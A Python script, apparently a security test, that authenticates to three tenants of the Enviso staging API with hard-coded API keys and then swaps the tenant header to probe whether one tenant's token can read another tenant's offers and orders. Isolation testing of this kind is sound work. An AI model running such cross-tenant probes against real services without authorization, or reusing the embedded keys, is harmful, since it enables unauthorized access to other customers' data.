"""
Cross-Tenant Attack Test for Enviso
Tests if JWT from Tenant A can access Tenant B data by swapping x-tenantsecretkey header
"""
import base64
import datetime
import hashlib
import requests
import json
from datetime import datetime, timezone
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

TENANTS = {
    'amusementpark': {
        'api_key': 'U4UZXl6SHESlNbYGxlKUFw==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC5Cgsk9aILmF4mwlHaGGVxjtxC
47ka2WScMUc0/bOCA1I8127XomXOKC2X8B4Zq0xt4CShiV8HyGhI15LnjjWKVpOw
hyjJfrmK5rNy26lw6S8goTX36ZrFK37zL/9hSUsvKCFu7krHqSZ0xz8Pse/sgWu2
yArbVWyUqU/KScTIZwIDAQAB
-----END PUBLIC KEY-----"""
    },
    'attraction': {
        'api_key': '5hY6TIlFH0iiJspcTpJDIQ==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDVNs0dPcjseNHyLNC1UtTkpubj
iZaSMIJkEjsXLrXeg5LEhIF71z6DYSIHr7wQz8xQquLNAc6ZkJ9GE5nebRWpbKLE
3eEp7TihTRo91TjRcmEhszHoxWTio8XPw3Iv8QHz7xVVXz/EqBcvUH6PFOXwgLZx
gHM7f/bUP3lnfjZxewIDAQAB
-----END PUBLIC KEY-----"""
    },
    'zoo': {
        'api_key': 'o1yNoE4iSkaEcYSX4k0MOw==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCDDn68uyvkoauRt/QsT0WfEj4d
FrCR6/9gd3EOeOLt4FcRgqbocQ62qmTVoyPcN5ikUIYke7CtC7815XA8b7/aZ5U1
1BKykoe22qdtI5yTU2YSx9tGsqhPE9g5NeMSYGrMQZBhJP8XdRrCJ22Vo2ryGna5
2T6qCHcTpte1LKwoBQIDAQAB
-----END PUBLIC KEY-----"""
    }
}

def login(tenant):
    t = TENANTS[tenant]
    timestamp = datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%S.%f')[:-3] + 'Z'
    message = f"{t['api_key']}_{timestamp}"
    sha_hash = hashlib.sha256(message.encode()).hexdigest()
    rsa_key = RSA.importKey(t['api_secret'])
    cipher = PKCS1_v1_5.new(rsa_key)
    signature = base64.b64encode(cipher.encrypt(sha_hash.encode())).decode()
    
    response = requests.post(
        'https://api.staging-enviso.io/authenticationapi/v1/login',
        json={'apikey': t['api_key'], 'timestamp': timestamp, 'signature': signature},
        headers={'x-api-key': t['api_key'], 'Content-Type': 'application/json'}
    )
    data = response.json()
    return data['authToken']

def test_endpoint(token, api_key, tenant_secret, endpoint, test_name):
    print(f"\n{'='*60}")
    print(f"TEST: {test_name}")
    print(f"Endpoint: {endpoint}")
    print(f"Token source: {api_key[:15]}...")
    print(f"TenantSecret: {tenant_secret[:15]}...")
    
    r = requests.get(
        f'https://api.staging-enviso.io{endpoint}',
        headers={
            'Authorization': f'Bearer {token}',
            'x-api-key': api_key,
            'x-tenantsecretkey': tenant_secret,
            'Content-Type': 'application/json'
        }
    )
    
    print(f"Status: {r.status_code}")
    
    try:
        data = r.json()
        if isinstance(data, list):
            print(f"Response: Array with {len(data)} items")
            if len(data) > 0:
                print(f"First item keys: {list(data[0].keys()) if isinstance(data[0], dict) else 'N/A'}")
        else:
            print(f"Response: {json.dumps(data, indent=2)[:500]}")
    except:
        print(f"Response: {r.text[:500]}")
    
    return r.status_code, r.text

if __name__ == "__main__":
    print("=" * 60)
    print("ENVISO CROSS-TENANT ATTACK TEST")
    print("=" * 60)
    
    # Get tokens for all tenants
    print("\n[*] Authenticating to all tenants...")
    tokens = {}
    for tenant in ['amusementpark', 'attraction', 'zoo']:
        print(f"    Logging in to {tenant}...")
        tokens[tenant] = login(tenant)
        print(f"    [OK] Got token: {tokens[tenant][:40]}...")
    
    # NORMAL REQUEST - should work
    test_endpoint(
        tokens['amusementpark'],
        TENANTS['amusementpark']['api_key'],
        TENANTS['amusementpark']['api_key'],  # Same tenant
        '/directsellingapi/v4/offers',
        'BASELINE: AmusementPark token + AmusementPark key'
    )
    
    # CROSS-TENANT TEST 1: Amusement token -> Attraction resources
    test_endpoint(
        tokens['amusementpark'],
        TENANTS['amusementpark']['api_key'],
        TENANTS['attraction']['api_key'],  # DIFFERENT tenant!
        '/directsellingapi/v4/offers',
        'CROSS-TENANT: AmusementPark token + Attraction key'
    )
    
    # CROSS-TENANT TEST 2: Attraction token -> Zoo resources
    test_endpoint(
        tokens['attraction'],
        TENANTS['attraction']['api_key'],
        TENANTS['zoo']['api_key'],  # DIFFERENT tenant!
        '/directsellingapi/v4/offers',
        'CROSS-TENANT: Attraction token + Zoo key'
    )
    
    # CROSS-TENANT TEST 3: Try order center
    test_endpoint(
        tokens['amusementpark'],
        TENANTS['amusementpark']['api_key'],
        TENANTS['attraction']['api_key'],
        '/ordercenterapi/v1/orders',
        'CROSS-TENANT: AmusementPark token -> Attraction orders'
    )
    
    print("\n" + "=" * 60)
    print("ANALYSIS:")
    print("If cross-tenant tests return 200 with data, tenant isolation is BROKEN!")
    print("If they return 401/403, tenant isolation is working correctly.")
    print("=" * 60)
